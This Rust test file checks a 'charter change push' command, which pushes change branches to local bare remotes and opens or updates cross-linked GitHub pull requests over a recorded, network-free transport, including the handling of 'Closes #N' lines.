// Copyright 2026 Purlis
// SPDX-License-Identifier: Apache-2.0

//! `charter change push` against real clones, each with a local bare remote, and a GitHub
//! backend over the recorded transport, which answers only the requests a test wrote down and
//! fails every other one. Nothing reaches a network: each clone's `origin` is in the SSH form,
//! and `push_with`'s route hands git the bare repository in place of the HTTPS URL printed. No
//! clone's own config rewrites a URL, since a clone whose config would is refused.

use std::path::{Path, PathBuf};
use std::sync::Arc;

use serde_json::{Value, json};

use super::*;
use crate::change::{Member, store};
use crate::forge::recorded::Recorded;

const SLUG: &str = "api-2";
const BRANCH: &str = "change/api-2";
const SHA: &str = "6dcb09b5b57875f334f61aebed695e2e4193db5e";

fn run(dir: &Path, args: &[&str]) -> String {
    let done = crate::testgit::run(dir, args);
    assert!(done.ok(), "git {args:?} failed: {done:?}");
    done.out
}

struct World {
    _dir: tempfile::TempDir,
    plane: PathBuf,
    top: PathBuf,
    /// The host of every forge request the last push sent, in order.
    asked_hosts: std::cell::RefCell<Vec<String>>,
    /// A loose ref the next plan spoils, once it has read the commit the ref was at.
    spoiled_by_the_plan: std::cell::RefCell<Option<PathBuf>>,
}

/// The recorded transport, noting the host of every request sent through it.
struct NotingHosts {
    recorded: Arc<Recorded>,
    hosts: std::sync::Mutex<Vec<String>>,
}

impl crate::forge::transport::Transport for NotingHosts {
    fn send(
        &self,
        forge: &crate::forge::Forge,
        call: &crate::forge::transport::Call,
    ) -> Result<crate::forge::transport::Reply, crate::forge::transport::NoAnswer> {
        self.hosts.lock().unwrap().push(forge.host.clone());
        self.recorded.send(forge, call)
    }

    fn check_auth(&self, forge: &crate::forge::Forge) -> Result<(), crate::forge::ForgeError> {
        self.recorded.check_auth(forge)
    }
}

impl World {
    /// A plane saying `toml`, with a workspace `alpha` and no clones yet.
    fn new(toml: &str) -> World {
        let dir = tempfile::tempdir().unwrap();
        let top = dir.path().canonicalize().unwrap();
        let plane = top.join("plane");
        std::fs::create_dir_all(plane.join("workspaces/alpha")).unwrap();
        std::fs::write(plane.join("charter.toml"), toml).unwrap();
        World {
            _dir: dir,
            plane,
            top,
            asked_hosts: std::cell::RefCell::default(),
            spoiled_by_the_plan: std::cell::RefCell::default(),
        }
    }

    /// A clone `alpha/<repo>` of `github.com/acme/<repo>`: [`World::clone_on`].
    fn clone(&self, repo: &str) -> PathBuf {
        self.clone_on("github.com", "acme", repo)
    }

    /// A clone `alpha/<repo>` whose origin is `<repo>` under `namespace` on `host`, in the SSH
    /// form, and whose `main` is on its bare remote, with the change's branch one commit ahead
    /// of it and not pushed.
    fn clone_on(&self, host: &str, namespace: &str, repo: &str) -> PathBuf {
        let clone = self.plane.join("workspaces/alpha").join(repo);
        std::fs::create_dir_all(&clone).unwrap();
        run(&clone, &["init", "-q", "-b", "main", "."]);
        run(&clone, &["config", "user.name", "Fixture"]);
        run(&clone, &["config", "user.email", "fixture@example.invalid"]);
        std::fs::write(clone.join("README.md"), "one\n").unwrap();
        run(&clone, &["add", "-A"]);
        run(&clone, &["commit", "-q", "-m", "one"]);
        let bare = self.bare_in(namespace, repo);
        std::fs::create_dir_all(&bare).unwrap();
        run(&bare, &["init", "-q", "--bare", "-b", "main", "."]);
        let ssh = format!("git@{host}:{namespace}/{repo}.git");
        run(&clone, &["remote", "add", "origin", &ssh]);
        let at = bare.display().to_string();
        run(&clone, &["push", "-q", &at, "main"]);
        run(
            &clone,
            &["fetch", "-q", &at, "+refs/heads/*:refs/remotes/origin/*"],
        );
        run(
            &clone,
            &[
                "symbolic-ref",
                "refs/remotes/origin/HEAD",
                "refs/remotes/origin/main",
            ],
        );
        run(&clone, &["switch", "-q", "-c", BRANCH]);
        std::fs::write(clone.join("api.rs"), "pub fn two() {}\n").unwrap();
        run(&clone, &["add", "-A"]);
        run(&clone, &["commit", "-q", "-m", "two"]);
        crate::repos::clone_at(&self.plane, "alpha", repo)
            .expect("the clone is the workspace's")
            .path
    }

    /// The bare remote a printed `https://<host>/<namespace>/<repo>.git` stands for, as a
    /// `file://` URL: every host's repos share one tree here, by namespace.
    fn route(&self, https: &str) -> String {
        // The plan asks here, past reading where the branch is.
        if let Some(loose) = self.spoiled_by_the_plan.borrow_mut().take() {
            std::fs::write(loose, "garbage\n").unwrap();
        }
        let (_, path) = https
            .strip_prefix("https://")
            .and_then(|rest| rest.split_once('/'))
            .unwrap_or_else(|| panic!("not an HTTPS destination: {https}"));
        format!("file://{}/forge/{path}", self.top.display())
    }

    fn bare(&self, repo: &str) -> PathBuf {
        self.bare_in("acme", repo)
    }

    /// The bare remote of `<repo>` under `namespace`.
    fn bare_in(&self, namespace: &str, repo: &str) -> PathBuf {
        self.top.join(format!("forge/{namespace}/{repo}.git"))
    }

    /// The commit the bare remote's `branch` is at, if it has one.
    fn remote_has(&self, repo: &str, branch: &str) -> Option<String> {
        self.remote_in_has("acme", repo, branch)
    }

    /// [`World::remote_has`] of `<repo>` under `namespace`.
    fn remote_in_has(&self, namespace: &str, repo: &str, branch: &str) -> Option<String> {
        let found = crate::testgit::run(
            &self.bare_in(namespace, repo),
            &["rev-parse", &format!("refs/heads/{branch}")],
        );
        found.ok().then(|| found.out.trim().to_string())
    }

    /// The change, over `members`: `(repo, needs)`.
    fn change(&self, members: &[(&str, &[&str])]) {
        let mut record = Record::new(SLUG, "bump the api", "t", "2026-10-02T00:00:00+00:00");
        for (repo, needs) in members {
            record.members.push(Member {
                repo: (*repo).into(),
                branch: BRANCH.into(),
                needs: needs.iter().map(|n| (*n).to_string()).collect(),
            });
        }
        store::write(&self.plane, "alpha", &record).unwrap();
    }

    /// `charter change push`, every forge question answered by `exchanges`. The exit code,
    /// what was said, and the recording, to check nothing recorded went unasked.
    fn push(&self, exchanges: Value) -> (u8, String, Arc<Recorded>) {
        self.push_as(None, exchanges)
    }

    /// What the window names before its Push asks the operator (#474), and what was said.
    fn destinations(&self) -> (Result<Vec<Destination>, u8>, String) {
        let mut said = String::new();
        let found = destinations_with(
            &self.plane,
            "alpha",
            SLUG,
            &|https: &str| self.route(https),
            &mut |line: Say| {
                said.push_str(&line.to_string());
                said.push('\n');
            },
        );
        (found, said)
    }

    /// [`World::push`], or, given what the operator `confirmed`, the window's Push.
    fn push_as(
        &self,
        confirmed: Option<&[Destination]>,
        exchanges: Value,
    ) -> (u8, String, Arc<Recorded>) {
        self.push_closing_as(confirmed, &[], exchanges)
    }

    /// [`World::push`], each member a [`Closing`] names carrying its line (W14).
    fn push_closing(&self, closing: &[Closing], exchanges: Value) -> (u8, String, Arc<Recorded>) {
        self.push_closing_as(None, closing, exchanges)
    }

    fn push_closing_as(
        &self,
        confirmed: Option<&[Destination]>,
        closing: &[Closing],
        exchanges: Value,
    ) -> (u8, String, Arc<Recorded>) {
        let text = json!({"source": "GitHub REST API version 2022-11-28, pulls",
                          "exchanges": exchanges});
        let recorded = Arc::new(Recorded::parse(&text.to_string()).unwrap());
        let transport = Arc::new(NotingHosts {
            recorded: recorded.clone(),
            hosts: std::sync::Mutex::default(),
        });
        let mut said = String::new();
        let mut say = |line: Say| {
            said.push_str(&line.to_string());
            said.push('\n');
        };
        let backend_of = |repo: &Repo| repo.forge.backend_over(transport.clone());
        let route = |https: &str| self.route(https);
        let code = match confirmed {
            None => push_closing_with(
                &self.plane,
                "alpha",
                SLUG,
                closing,
                &backend_of,
                &route,
                &mut say,
            ),
            Some(confirmed) => push_confirmed_closing_with(
                &self.plane,
                "alpha",
                SLUG,
                confirmed,
                closing,
                &backend_of,
                &route,
                &mut say,
            ),
        };
        *self.asked_hosts.borrow_mut() = transport.hosts.lock().unwrap().clone();
        (code, said, recorded)
    }
}

fn get(path: &str, out: Value) -> Value {
    json!({"call": {"endpoint": {"rest": {"method": null, "path": path}}, "fields": []},
           "reply": {"code": 0, "out": out.to_string()}})
}

fn write(method: &str, path: &str, fields: Value, out: Value) -> Value {
    json!({"call": {"endpoint": {"rest": {"method": method, "path": path}}, "fields": fields},
           "reply": {"code": 0, "out": out.to_string()}})
}

fn none_from_the_branch(repo: &str) -> Value {
    get(
        &format!("repos/acme/{repo}/pulls?state=all&head=acme:change%2Fapi-2&per_page=1"),
        json!([]),
    )
}

fn open_from_the_branch(repo: &str, n: u64) -> Value {
    get(
        &format!("repos/acme/{repo}/pulls?state=all&head=acme:change%2Fapi-2&per_page=1"),
        json!([{"number": n, "html_url": format!("https://github.com/acme/{repo}/pull/{n}"),
                "state": "open",
                "head": {"sha": SHA, "ref": BRANCH, "repo": {"full_name": format!("acme/{repo}")}}}]),
    )
}

/// The open-or-update of a request that does not exist yet: the lookup, then the `POST`.
fn opened(repo: &str, n: u64, body: &str) -> [Value; 2] {
    [
        get(
            &format!(
                "repos/acme/{repo}/pulls?state=open&head=acme:change%2Fapi-2&base=main&per_page=1"
            ),
            json!([]),
        ),
        write(
            "POST",
            &format!("repos/acme/{repo}/pulls"),
            json!([{"text": ["head", BRANCH]}, {"text": ["base", "main"]},
                   {"text": ["title", format!("api-2: {repo}")]}, {"text": ["body", body]}]),
            json!({"number": n, "html_url": format!("https://github.com/acme/{repo}/pull/{n}"),
                   "state": "open"}),
        ),
    ]
}

fn body_is(repo: &str, n: u64, body: &str) -> Value {
    get(
        &format!("repos/acme/{repo}/pulls/{n}"),
        json!({"number": n, "body": body}),
    )
}

fn body_set(repo: &str, n: u64, body: &str) -> Value {
    write(
        "PATCH",
        &format!("repos/acme/{repo}/pulls/{n}"),
        json!([{"text": ["body", body]}]),
        json!({"number": n}),
    )
}

/// What charter writes when it opens a request: the `why`, and a block with no request yet.
const NEW_BODY: &str = "bump the api

<!-- BEGIN purlis change — GENERATED by `purlis change push`; do not edit by hand. -->
**Cross-repo change: `api-2`** — bump the api

| repo | request | needs |
|---|---|---|
| widget | — | — |
| gadget | — | widget |
<!-- END purlis change -->";

/// The same once both requests are open.
const BOTH: &str = "bump the api

<!-- BEGIN purlis change — GENERATED by `purlis change push`; do not edit by hand. -->
**Cross-repo change: `api-2`** — bump the api

| repo | request | needs |
|---|---|---|
| widget | acme/widget#7 | — |
| gadget | acme/gadget#9 | widget |
<!-- END purlis change -->";

fn first_push(world: &World) -> (u8, String, Arc<Recorded>) {
    let [w1, w2] = opened("widget", 7, NEW_BODY);
    let [g1, g2] = opened("gadget", 9, NEW_BODY);
    world.push(json!([
        none_from_the_branch("widget"),
        w1,
        w2,
        none_from_the_branch("gadget"),
        g1,
        g2,
        body_is("gadget", 9, NEW_BODY),
        body_set("gadget", 9, BOTH),
        body_is("widget", 7, NEW_BODY),
        body_set("widget", 7, BOTH),
    ]))
}

#[test]
fn every_members_branch_is_pushed_and_its_request_opened_carrying_the_cross_link_block() {
    let world = World::new("schema = 1\n");
    let widget = world.clone("widget");
    world.clone("gadget");
    world.change(&[("widget", &[]), ("gadget", &["widget"])]);
    let (code, said, recorded) = first_push(&world);
    assert_eq!(code, 0, "{said}");
    assert_eq!(recorded.unspent(), Vec::new(), "{said}");
    let head = run(&widget, &["rev-parse", BRANCH]).trim().to_string();
    assert_eq!(world.remote_has("widget", BRANCH), Some(head));
    assert!(world.remote_has("gadget", BRANCH).is_some());
    assert!(said.contains("widget#7") || said.contains("#7"), "{said}");
    assert!(said.contains("cross-link block written into 2"), "{said}");
}

#[test]
fn each_repo_branch_and_destination_is_said_before_anything_is_pushed() {
    let world = World::new("schema = 1\n");
    world.clone("widget");
    world.clone("gadget");
    world.change(&[("widget", &[]), ("gadget", &["widget"])]);
    let (_, said, _) = first_push(&world);
    let plan = said
        .find("widget  change/api-2 → https://github.com/acme/widget.git, its request into main")
        .unwrap_or_else(|| panic!("no plan line for widget:\n{said}"));
    assert!(
        said.contains("gadget  change/api-2 → https://github.com/acme/gadget.git"),
        "{said}"
    );
    let first_result = said.find("opened").expect("a request opened");
    assert!(plan < first_result, "the plan comes first:\n{said}");
}

#[test]
fn a_second_push_opens_no_second_request_and_writes_no_description_that_is_current() {
    let world = World::new("schema = 1\n");
    world.clone("widget");
    world.clone("gadget");
    world.change(&[("widget", &[]), ("gadget", &["widget"])]);
    let (code, said, _) = first_push(&world);
    assert_eq!(code, 0, "{said}");
    // No POST and no PATCH is recorded: either one fails the run as a request nobody wrote
    // down.
    let (code, said, recorded) = world.push(json!([
        open_from_the_branch("widget", 7),
        open_from_the_branch("gadget", 9),
        body_is("gadget", 9, BOTH),
        body_is("widget", 7, BOTH),
    ]));
    assert_eq!(code, 0, "{said}");
    assert_eq!(recorded.unspent(), Vec::new(), "{said}");
    assert!(said.contains("already current in 2"), "{said}");
}

#[test]
fn when_membership_changes_the_block_is_replaced_in_place_and_the_rest_of_the_description_kept() {
    let world = World::new("schema = 1\n");
    world.clone("widget");
    world.clone("gadget");
    world.change(&[("widget", &[])]);
    // A request opened before the rename carries the charter markers: its block is found and
    // rewritten in place under the purlis ones, never written a second time (V93j).
    let theirs = format!(
        "Reviewed by Ann.\n\n{}\n\nShip after Friday.",
        before_the_rename(BOTH)
    );
    let ours = "Reviewed by Ann.

bump the api

<!-- BEGIN purlis change — GENERATED by `purlis change push`; do not edit by hand. -->
**Cross-repo change: `api-2`** — bump the api

| repo | request | needs |
|---|---|---|
| widget | acme/widget#7 | — |
<!-- END purlis change -->

Ship after Friday.";
    let (code, said, recorded) = world.push(json!([
        open_from_the_branch("widget", 7),
        body_is("widget", 7, &theirs),
        body_set("widget", 7, ours),
    ]));
    assert_eq!(code, 0, "{said}");
    assert_eq!(recorded.unspent(), Vec::new(), "{said}");
}

#[test]
fn a_description_without_charters_block_is_left_alone_and_named() {
    let world = World::new("schema = 1\n");
    world.clone("widget");
    world.change(&[("widget", &[])]);
    let (code, said, recorded) = world.push(json!([
        open_from_the_branch("widget", 7),
        body_is("widget", 7, "A person's own words."),
    ]));
    assert_eq!(code, 1, "{said}");
    assert_eq!(recorded.unspent(), Vec::new(), "{said}");
    assert!(said.contains("left it as it is"), "{said}");
}

#[test]
fn every_git_call_is_recorded_and_the_push_is_one_refspec_with_no_force() {
    let world = World::new("schema = 1\n");
    let widget = world.clone("widget");
    world.clone("gadget");
    world.change(&[("widget", &[]), ("gadget", &["widget"])]);
    let head = run(&widget, &["rev-parse", BRANCH]);
    let head = head.trim();
    let before = crate::worktree::git::tally::asked(&widget).len();
    let (code, said, _) = first_push(&world);
    assert_eq!(code, 0, "{said}");
    let asked = crate::worktree::git::tally::asked(&widget)[before..].to_vec();
    let refspec = format!("{head}^{{commit}}:refs/heads/{BRANCH}");
    let commit = format!("{head}^{{commit}}");
    let to = world.route("https://github.com/acme/widget.git");
    assert_eq!(
        asked,
        [
            vec!["remote", "get-url", "origin"],
            vec!["remote", "get-url", "origin"],
            vec!["check-ref-format", "refs/heads/change/api-2"],
            vec![
                "rev-parse",
                "--verify",
                "--quiet",
                "refs/heads/change/api-2^{commit}"
            ],
            vec![
                "config",
                "--get-regexp",
                r"^(url\..*\.pushinsteadof|remote\..*\.pushurl)$"
            ],
            vec![
                "-c",
                "push.followTags=false",
                "-c",
                "push.pushOption=",
                "-c",
                "push.recurseSubmodules=no",
                "ls-remote",
                "--get-url",
                to.as_str()
            ],
            vec![
                "symbolic-ref",
                "--quiet",
                "--short",
                "refs/remotes/origin/HEAD"
            ],
            vec![
                "rev-parse",
                "--verify",
                "--quiet",
                "refs/heads/change/api-2^{commit}"
            ],
            vec!["rev-parse", "--verify", "--quiet", commit.as_str()],
            vec![
                "for-each-ref",
                "--format=^%(objectname)",
                "refs/remotes/origin/"
            ],
            vec![
                "-c",
                "core.quotePath=false",
                "-c",
                "core.useReplaceRefs=false",
                "rev-list",
                "--objects",
                "--filter=blob:limit=1025",
                "--ignore-missing",
                "--stdin",
                head
            ],
            vec![
                "-c",
                "core.useReplaceRefs=false",
                "cat-file",
                "--batch-check"
            ],
            vec![
                "-c",
                "push.followTags=false",
                "-c",
                "push.pushOption=",
                "-c",
                "push.recurseSubmodules=no",
                "push",
                to.as_str(),
                refspec.as_str()
            ],
            // The network log lists the URL as git's rewrites send it (#1828): read from
            // config, connecting to nothing.
            vec![
                "-c",
                "push.followTags=false",
                "-c",
                "push.pushOption=",
                "-c",
                "push.recurseSubmodules=no",
                "config",
                "-z",
                "--get-regexp",
                r"^url\..*\.(push)?insteadof$"
            ],
            vec!["update-ref", "refs/remotes/origin/change/api-2", head],
        ]
        .map(|argv| argv.iter().map(|a| a.to_string()).collect::<Vec<_>>()),
        "{said}"
    );
    for argv in &asked {
        for arg in argv {
            assert!(
                !arg.starts_with('+') && !arg.starts_with("--force") && arg != "-f",
                "a force in {argv:?}"
            );
            assert!(
                !["--mirror", "--delete", "-d", "--all", "--tags"].contains(&arg.as_str()),
                "{arg} in {argv:?}"
            );
        }
    }
}

#[test]
fn a_member_that_is_not_a_repo_here_is_refused_by_name_and_the_others_still_pushed() {
    let world = World::new("schema = 1\n");
    world.clone("widget");
    world.change(&[("widget", &[]), ("gadget", &["widget"])]);
    let one = "bump the api

<!-- BEGIN purlis change — GENERATED by `purlis change push`; do not edit by hand. -->
**Cross-repo change: `api-2`** — bump the api

| repo | request | needs |
|---|---|---|
| widget | acme/widget#7 | — |
| gadget | — | widget |
<!-- END purlis change -->";
    let [w1, w2] = opened("widget", 7, NEW_BODY);
    let (code, said, recorded) = world.push(json!([
        none_from_the_branch("widget"),
        w1,
        w2,
        body_is("widget", 7, NEW_BODY),
        body_set("widget", 7, one),
    ]));
    // 1, as the Python charter answered: the run did not do everything it was asked.
    assert_eq!(code, 1, "{said}");
    assert_eq!(recorded.unspent(), Vec::new(), "{said}");
    assert!(
        said.contains("gadget: not a repo in workspace 'alpha'"),
        "{said}"
    );
    assert!(said.contains("purlis clone gadget -w alpha"), "{said}");
    assert!(world.remote_has("widget", BRANCH).is_some());
}

#[test]
fn a_repo_whose_mode_is_off_is_still_pushed() {
    // `branch` is where a save's pull request goes. This verb reads no save setting, so the
    // request still goes into the repo's default branch, `main`.
    let world = World::new("schema = 1\n\n[repos.widget]\nmode = \"off\"\nbranch = \"release\"\n");
    let widget = world.clone("widget");
    world.change(&[("widget", &[])]);
    let lone_new = "bump the api

<!-- BEGIN purlis change — GENERATED by `purlis change push`; do not edit by hand. -->
**Cross-repo change: `api-2`** — bump the api

| repo | request | needs |
|---|---|---|
| widget | — | — |
<!-- END purlis change -->";
    let lone = lone_new.replace("| widget | — |", "| widget | acme/widget#7 |");
    let [w1, w2] = opened("widget", 7, lone_new);
    let (code, said, recorded) = world.push(json!([
        none_from_the_branch("widget"),
        w1,
        w2,
        body_is("widget", 7, lone_new),
        body_set("widget", 7, &lone),
    ]));
    assert_eq!(code, 0, "{said}");
    assert_eq!(recorded.unspent(), Vec::new(), "{said}");
    let head = run(&widget, &["rev-parse", BRANCH]).trim().to_string();
    assert_eq!(world.remote_has("widget", BRANCH), Some(head));
}

#[test]
fn a_change_with_no_members_is_refused() {
    let world = World::new("schema = 1\n");
    world.change(&[]);
    let (code, said, _) = world.push(json!([]));
    assert_eq!(code, REFUSED, "{said}");
    assert!(said.contains("has no members"), "{said}");
}

#[test]
fn the_splice_refuses_a_missing_doubled_reversed_or_fenced_block() {
    let block = format!("{BLOCK_BEGIN}\nnew\n{BLOCK_END}");
    let one = format!("a\n{BLOCK_BEGIN}\nold\n{BLOCK_END}\nb");
    assert_eq!(splice(&one, &block), Some(format!("a\n{block}\nb")));
    assert_eq!(splice("no markers", &block), None);
    assert_eq!(splice(&format!("{one}\n{one}"), &block), None);
    assert_eq!(splice(&format!("{BLOCK_END}\n{BLOCK_BEGIN}"), &block), None);
    assert_eq!(splice(&format!("```\n{one}\n```"), &block), None);
    assert_eq!(splice(&format!("~~~\n{one}\n~~~"), &block), None);
}

#[test]
fn a_why_cannot_add_a_row_or_a_column_to_the_block() {
    let mut record = Record::new(SLUG, "a | b", "t", "2026-10-02T00:00:00+00:00");
    record.members.push(Member {
        repo: "widget".into(),
        branch: BRANCH.into(),
        needs: vec![],
    });
    let block = block(&record, &|_| None, "github.com");
    assert!(block.contains("— a \\| b"), "{block}");
    assert_eq!(block.lines().count(), 7, "{block}");
}

/// The lone-member scene: `widget` opened as #7 and its block written.
fn lone_member(world: &World) -> (u8, String, Arc<Recorded>) {
    let lone_new = "bump the api

<!-- BEGIN purlis change — GENERATED by `purlis change push`; do not edit by hand. -->
**Cross-repo change: `api-2`** — bump the api

| repo | request | needs |
|---|---|---|
| widget | — | — |
<!-- END purlis change -->";
    let lone = lone_new.replace("| widget | — |", "| widget | acme/widget#7 |");
    let [w1, w2] = opened("widget", 7, lone_new);
    world.push(json!([
        none_from_the_branch("widget"),
        w1,
        w2,
        body_is("widget", 7, lone_new),
        body_set("widget", 7, &lone),
    ]))
}

/// `acme/<path>`'s repo on `host`, a GitHub.
fn github_repo(host: &str, path: &str) -> Repo {
    Repo {
        forge: crate::forge::Forge {
            kind: crate::forge::Kind::GitHub,
            host: host.into(),
        },
        path: path.into(),
    }
}

/// A start's closing `line` for `widget`'s branch (W14).
fn closing_widget(line: &str) -> Closing {
    Closing {
        repo: github_repo("github.com", "acme/widget"),
        branch: BRANCH.into(),
        line: line.into(),
    }
}

fn closes_widget() -> Vec<Closing> {
    vec![closing_widget("Closes #12")]
}

/// The lone member's description with its closing line under the table, inside the block.
fn with_closing(body: &str) -> String {
    body.replace(
        "\n<!-- END purlis change -->",
        "\n\nCloses #12\n<!-- END purlis change -->",
    )
}

const LONE_NEW: &str = "bump the api

<!-- BEGIN purlis change — GENERATED by `purlis change push`; do not edit by hand. -->
**Cross-repo change: `api-2`** — bump the api

| repo | request | needs |
|---|---|---|
| widget | — | — |
<!-- END purlis change -->";

#[test]
fn a_starts_closing_line_is_in_the_request_it_opens_and_a_re_push_writes_no_second() {
    let world = World::new("schema = 1\n");
    world.clone("widget");
    world.change(&[("widget", &[])]);
    let new = with_closing(LONE_NEW);
    let lone = new.replace("| widget | — |", "| widget | acme/widget#7 |");
    let [w1, w2] = opened("widget", 7, &new);
    let (code, said, recorded) = world.push_closing(
        &closes_widget(),
        json!([
            none_from_the_branch("widget"),
            w1,
            w2,
            body_is("widget", 7, &new),
            body_set("widget", 7, &lone),
        ]),
    );
    assert_eq!(code, 0, "{said}");
    assert_eq!(recorded.unspent(), Vec::new(), "{said}");
    assert_eq!(lone.matches("Closes #12").count(), 1, "{lone}");
    // A re-push finds the line where it wrote it, and writes nothing: no PATCH is recorded.
    let (code, said, recorded) = world.push_closing(
        &closes_widget(),
        json!([
            open_from_the_branch("widget", 7),
            body_is("widget", 7, &lone),
        ]),
    );
    assert_eq!(code, 0, "{said}");
    assert_eq!(recorded.unspent(), Vec::new(), "{said}");
    assert!(said.contains("already current in 1"), "{said}");
}

#[test]
fn a_description_that_already_says_the_closing_line_gets_no_second_in_the_block() {
    let world = World::new("schema = 1\n");
    world.clone("widget");
    world.change(&[("widget", &[])]);
    let lone = LONE_NEW.replace("| widget | — |", "| widget | acme/widget#7 |");
    let theirs = format!("closes #12\n\n{}", with_closing(LONE_NEW));
    let (code, said, recorded) = world.push_closing(
        &closes_widget(),
        json!([
            open_from_the_branch("widget", 7),
            body_is("widget", 7, &theirs),
            body_set("widget", 7, &format!("closes #12\n\n{lone}")),
        ]),
    );
    assert_eq!(code, 0, "{said}");
    assert_eq!(recorded.unspent(), Vec::new(), "{said}");
}

#[test]
fn a_closing_for_another_branch_or_repo_is_not_written() {
    let world = World::new("schema = 1\n");
    world.clone("widget");
    world.change(&[("widget", &[])]);
    let lone = LONE_NEW.replace("| widget | — |", "| widget | acme/widget#7 |");
    let elsewhere = [
        Closing {
            branch: "12-another-branch".into(),
            ..closing_widget("Closes #12")
        },
        Closing {
            repo: github_repo("github.com", "acme/gadget"),
            ..closing_widget("Closes #13")
        },
        // A mirror on another host, at the same path and on the same branch: its #14 is not
        // this repo's.
        Closing {
            repo: github_repo("github.acme.test", "acme/widget"),
            ..closing_widget("Closes #14")
        },
    ];
    let (code, said, recorded) = world.push_closing(
        &elsewhere,
        json!([
            open_from_the_branch("widget", 7),
            body_is("widget", 7, &lone),
        ]),
    );
    assert_eq!(code, 0, "{said}");
    assert_eq!(recorded.unspent(), Vec::new(), "{said}");
}

/// `widget`'s request #7 once open, its block holding `Closes #12`.
fn lone_closing() -> String {
    with_closing(LONE_NEW).replace("| widget | — |", "| widget | acme/widget#7 |")
}

#[test]
fn a_plain_push_after_a_start_keeps_the_closing_line_its_block_holds() {
    let world = World::new("schema = 1\n");
    world.clone("widget");
    world.change(&[("widget", &[])]);
    let lone = lone_closing();
    // `purlis change push`, handed no closing: the block is current, so nothing is written.
    let (code, said, recorded) = world.push(json!([
        open_from_the_branch("widget", 7),
        body_is("widget", 7, &lone),
    ]));
    assert_eq!(code, 0, "{said}");
    assert_eq!(recorded.unspent(), Vec::new(), "{said}");
    assert!(said.contains("already current in 1"), "{said}");
}

#[test]
fn a_confirmed_push_after_a_start_keeps_the_closing_line_its_block_holds() {
    let world = World::new("schema = 1\n");
    world.clone("widget");
    world.change(&[("widget", &[])]);
    let lone = lone_closing();
    let confirmed = [destination(&world, "widget")];
    // The window's Push, handed no closing.
    let (code, said, recorded) = world.push_as(
        Some(&confirmed),
        json!([
            open_from_the_branch("widget", 7),
            body_is("widget", 7, &lone),
        ]),
    );
    assert_eq!((code, recorded.unspent()), (0, Vec::new()), "{said}");
    assert!(said.contains("already current in 1"), "{said}");
}

#[test]
fn a_confirmed_push_handed_a_closing_writes_its_line() {
    let world = World::new("schema = 1\n");
    world.clone("widget");
    world.change(&[("widget", &[])]);
    let lone = LONE_NEW.replace("| widget | — |", "| widget | acme/widget#7 |");
    let confirmed = [destination(&world, "widget")];
    let (code, said, recorded) = world.push_closing_as(
        Some(&confirmed),
        &closes_widget(),
        json!([
            open_from_the_branch("widget", 7),
            body_is("widget", 7, &lone),
            body_set("widget", 7, &lone_closing()),
        ]),
    );
    assert_eq!((code, recorded.unspent()), (0, Vec::new()), "{said}");
}

#[test]
fn a_push_handed_another_closing_for_the_member_writes_the_one_it_was_handed() {
    let world = World::new("schema = 1\n");
    world.clone("widget");
    world.change(&[("widget", &[])]);
    let lone = lone_closing();
    let (code, said, recorded) = world.push_closing(
        &[closing_widget("Closes #13")],
        json!([
            open_from_the_branch("widget", 7),
            body_is("widget", 7, &lone),
            body_set("widget", 7, &lone.replace("Closes #12", "Closes #13")),
        ]),
    );
    assert_eq!(code, 0, "{said}");
    assert_eq!(recorded.unspent(), Vec::new(), "{said}");
}

#[test]
fn a_plain_push_on_a_description_with_both_markers_on_one_line_writes_the_block_and_no_held_line() {
    let world = World::new("schema = 1\n");
    world.clone("widget");
    world.change(&[("widget", &[])]);
    // Anyone who may edit the description can put both markers on one line, a closing between.
    let one_line = format!("bump the api\n\n{BLOCK_BEGIN} Closes #12 {BLOCK_END}");
    let lone = LONE_NEW.replace("| widget | — |", "| widget | acme/widget#7 |");
    let (code, said, recorded) = world.push(json!([
        open_from_the_branch("widget", 7),
        body_is("widget", 7, &one_line),
        body_set("widget", 7, &lone),
    ]));
    assert_eq!(code, 0, "{said}");
    assert_eq!(recorded.unspent(), Vec::new(), "{said}");
}

/// `lone_closing`'s block with its closing line's surroundings changed by `edit`.
fn held_after(edit: impl Fn(&str) -> String) -> Option<String> {
    held_closing(&edit(&lone_closing()))
}

#[test]
fn the_held_closing_is_the_blocks_last_line_under_a_blank_one_and_nothing_else() {
    assert_eq!(held_after(str::to_string), Some("Closes #12".to_string()));
    // A line under it: the closing is not the block's last line.
    assert_eq!(
        held_after(|b| b.replace("Closes #12\n", "Closes #12\nthanks\n")),
        None
    );
    // No blank line above it: it is one more row of the table.
    assert_eq!(
        held_after(|b| b.replace("|\n\nCloses #12", "|\nCloses #12")),
        None
    );
    // Trailing text after the number.
    assert_eq!(
        held_after(|b| b.replace("Closes #12\n", "Closes #12.\n")),
        None
    );
    assert_eq!(
        held_after(|b| b.replace("Closes #12\n", "Closes #12 and #13\n")),
        None
    );
}

#[test]
fn the_closing_line_in_a_fence_or_an_html_comment_outside_the_block_is_not_read_as_said() {
    let world = World::new("schema = 1\n");
    world.clone("widget");
    world.change(&[("widget", &[])]);
    let lone = LONE_NEW.replace("| widget | — |", "| widget | acme/widget#7 |");
    // Neither forge reads a fence or a comment for its closing words, so neither stands in for
    // the block's line.
    let theirs = "```\nCloses #12\n```\n\n~~~md\nCloses #12\n~~~\n\n<!-- Closes #12 -->\n\n<!--\nCloses #12\n-->\n\n";
    let (code, said, recorded) = world.push_closing(
        &closes_widget(),
        json!([
            open_from_the_branch("widget", 7),
            body_is("widget", 7, &format!("{theirs}{lone}")),
            body_set("widget", 7, &format!("{theirs}{}", lone_closing())),
        ]),
    );
    assert_eq!(code, 0, "{said}");
    assert_eq!(recorded.unspent(), Vec::new(), "{said}");
}

#[test]
fn says_reads_prose_and_not_fences_or_html_comments() {
    assert!(says("Some words.\n\n  closes #12  \n", "Closes #12"));
    assert!(says("<!-- a note --> Closes #12", "Closes #12"));
    assert!(says("```\nx\n```\nCloses #12", "Closes #12"));
    for text in [
        "```\nCloses #12\n```",
        "~~~\nCloses #12\n~~~",
        "```\n~~~\nCloses #12\n```",
        "<!-- Closes #12 -->",
        "<!--\nCloses #12\n-->",
        "Closes #12 for now",
    ] {
        assert!(!says(text, "Closes #12"), "{text:?}");
    }
}

#[test]
fn an_annotated_tag_is_never_sent_even_when_the_repo_follows_tags() {
    let world = World::new("schema = 1\n");
    let widget = world.clone("widget");
    run(&widget, &["config", "push.followTags", "true"]);
    run(&widget, &["tag", "-a", "v9", "-m", "nine"]);
    world.change(&[("widget", &[])]);
    let (code, said, _) = lone_member(&world);
    assert_eq!(code, 0, "{said}");
    assert!(world.remote_has("widget", BRANCH).is_some());
    let tags = run(&world.bare("widget"), &["tag", "-l"]);
    assert_eq!(tags.trim(), "", "a tag went with the branch");
}

#[test]
